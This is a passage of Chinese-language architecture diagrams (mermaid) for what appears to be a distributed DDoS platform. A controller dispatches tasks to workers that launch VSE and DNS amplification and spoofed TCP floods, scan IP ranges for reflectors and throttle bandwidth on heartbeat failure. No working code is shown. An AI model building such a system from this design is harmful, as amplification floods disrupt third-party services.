    H --> N["http.NewServeMux()"]
    N --> O["ListenAndServe(:8080)"]
```

### 2. Worker 生命周期

```mermaid
flowchart TD
    A["main.go: flag.Parse()"] --> B["GetWANIP()"]
    B --> C["生成节点 ID"]
    C --> D["worker.New()"]
    D --> E["worker.Connect()"]
    E --> F["worker.Run()"]
    F --> G["检测 root/admin + 自动检测带宽"]
    G --> H["fetchProxy()"]
    H --> I["register() RPC"]
    I -->|"ID 冲突"| J["Controller 分配新 ID"]
    I --> K["心跳循环: 每 3s"]
    K --> K1["collectSystemStats (CPU/内存)"]
    K1 --> L["Heartbeat RPC (含 CPU/内存)"]
    L -->|"待执行任务"| M["startTask()"]
    L -->|"取消任务"| N["stopTask()"]
    L -->|"连接错误"| O["熔断: 逐级降带宽/求生存"]
    M --> P["streamStats: 自适应 500ms-2s"]
    K --> Q["autoTuneThreads: 每 15s"]
```

### 3. 组合攻击全流程

```mermaid
sequenceDiagram
    participant UI as 仪表盘
    participant C as Controller
    participant W as Worker
    participant CS as ComboSession
    participant A1 as 子攻击1
    participant A2 as 子攻击2
    participant A3 as 子攻击3

    UI->>C: POST /api/tasks (method=combo, sub_attacks=[...])
    C->>C: 校验 + 创建 TaskInfo
    C-->>UI: task JSON + WS 推送
    W->>C: Heartbeat (每 3s)
    C-->>W: HeartbeatResp(task + sub_attacks)
    W->>W: fetchReflectorCache (5分钟TTL + 版本检查)
    W->>CS: StartComboAttack(cfg, subCfgs)
    CS->>A1: StartVSEAmplificationEx()
    CS->>A2: StartDNSAmplificationEx()
    CS->>A3: StartSpoofedTCPFloodEx()
    loop 聚合统计
        CS->>CS: trackComboRates (求和 PPS/BPS)
    end
    W->>C: ReportStats (组合聚合数据)
    C-->>UI: WS 更新
```

### 4. 攻击任务全流程

```mermaid
sequenceDiagram
    participant UI as 仪表盘
    participant C as Controller
    participant W as Worker
    participant ATK as 攻击引擎

    UI->>C: POST /api/tasks
    C->>C: 校验参数 + 检查 Worker
    C->>C: 创建 TaskInfo(pending)
    C-->>UI: task JSON + WS 推送
    W->>C: Heartbeat (每 3s)
    C->>C: 查找待分配任务(pending)
    C->>C: 派发给未领取的本 Worker
    C->>C: 全部在线 Worker 已领取? → 翻转 running
    C-->>W: HeartbeatResp(task)
    C-->>UI: WS 更新
    W->>ATK: 启动攻击
    ATK-->>W: AttackSession
    loop 自适应 500ms-2s
        W->>C: ReportStats
    end
    ATK->>ATK: 持续时间到期
    W->>C: ReportStats(finished)
    C-->>UI: WS 更新 (completed)
    Note over UI,ATK: 手动停止:
    UI->>C: POST /api/tasks/stop
    W->>C: Heartbeat
    C-->>W: HeartbeatResp(cancel)
    W->>ATK: session.Stop()
```

### 5. Worker 保护：心跳熔断

```mermaid
flowchart TD
    A["Heartbeat RPC"] --> B{失败?}
    B -->|否| C["failStreak = 0, 恢复限制"]
    B -->|是| D["failStreak 递增"]
    D --> E{failStreak?}
    E -->|1| F["监控 — 无动作"]
    E -->|2| G["带宽 → 50%"]
    E -->|3| H["带宽 → 1 Mbps (求生模式)"]
    E -->|4+| I["带宽 → 0.1 Mbps"]
    G --> J["恢复定时器: 10s"]
    H --> J
    I --> J
    J --> K{"3+次失败 & 10s已过?"}
    K -->|是| L["紧急: 停止所有攻击"]
    K -->|否| J
```

### 6. VSE 扫描器

```mermaid
flowchart TD
    A["UI: startScan()"] --> B{"单IP 或 IP段?"}
    B -->|单IP| C["POST /api/scan ip port"]
    B -->|IP段| D["POST /api/scan start end port"]
    C --> E["handleScan()"]
    D --> E
    E --> F{"ip 字段已设置?"}
    F -->|是| G["ScanIP() 3s 超时"]
    F -->|否| H["ScanRange() 信号量控制"]
    G --> I["ResolveUDPAddr"]
    H --> G
    I --> J["ListenUDP + WriteToUDP"]
    J --> K["ReadFromUDP 3s"]
    K -->|"0x49 INFO"| L["parseServerInfo()"]
    K -->|"0x41 CHALLENGE"| M["发送挑战码 + 再次读取"]
    M --> L
    L --> N["返回 ScanResult 至 UI"]
```

### 7. gRPC 协议

```mermaid
flowchart LR
    subgraph Controller
        NS["NodeService Server"]
    end
    subgraph Worker
        NC["NodeService Client"]
    end
    NC -->|"1. Register (CPU/内存信息)"| NS
    NS -->|"assigned_id"| NC
    NC -->|"2. Heartbeat 3s (CPU% + 内存)"| NS
    NS -->|"PendingTask / CancelTaskId"| NC
    NC -->|"3. ReportStats 流 自适应"| NS
    NS -->|"StatsAck"| NC
    NC -->|"4. Deregister"| NS
```

### 8. WebSocket 广播

```mermaid
sequenceDiagram
    participant UI as 仪表盘
    participant C as Controller
    participant MEM as wsClients

    UI->>C: GET /ws
    C->>C: 升级连接
    C-->>UI: nodes 数据
    loop 保活
        UI-->>C: ReadMessage
    end
    Note over C: 节点或任务变化
    C->>MEM: 遍历客户端
    MEM-->>UI: 广播 JSON
```

### 9. 离线节点检测

```mermaid
flowchart TD
    A["watchOfflineNodes: 5s 定时"] --> B["遍历所有节点"]
    B --> C{"最后心跳 > 15s?"}
    C -->|是| D["标记 OFFLINE"]
    C -->|否| E["跳过"]
    D --> R{"有节点掉线?"}
    R -->|是| S["重评估 pending 任务"]
    S --> T{"在线 Worker 已全部领取?"}
    T -->|是| U["翻转 running（自愈）"]
    T -->|否| F["WS 广播节点列表"]
    U --> F
    R -->|否| F
    E --> F
    F --> B
    G["Worker 心跳 3s"] --> H["更新时间戳"]
```

</details>
